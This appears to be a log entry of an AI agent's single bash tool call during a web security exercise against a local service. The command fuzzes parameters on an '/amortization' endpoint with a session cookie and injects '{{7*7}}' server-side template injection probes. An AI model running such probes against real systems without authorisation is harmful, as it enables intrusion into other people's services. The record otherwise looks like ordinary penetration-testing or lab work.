# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"C='session=eyJ1c2VyX2lkIjoxfQ.aw46kw.TU9a2N1LyWBODcM_IBJdw-bqvy4'\nB='http://127.0.0.1:32932'\nbase=$(curl -s \"$B/amortization?term=3\" -H \"Cookie: $C\" | wc -c)\necho \"baseline $base\"\nfor p in principal rate amount months p t q name template ssti cmd code expr data value debug payload page rows count input; do\n  out=$(curl -s -o /tmp/f.txt -w '%{http_code}' \"$B/amortization?term=3\u0026$p=7\" -H \"Cookie: $C\")\n  sz=$(wc -c \u003c/tmp/f.txt)\n  echo \"$p -\u003e $out $sz\"\ndone\nfor p in principal rate amount months p t q name template cmd expr; do\n  out=$(curl -s -o /tmp/f2.txt -w '%{http_code}' \"$B/amortization?term=3\u0026$p=%7B%7B7*7%7D%7D\" -H \"Cookie: $C\")\n  echo \"SSTI $p -\u003e $out $(head -c 50 /tmp/f2.txt|tr -d '\\n')\"\ndone","timeout":60},"identifier":"param_fuzz_amort"}
```

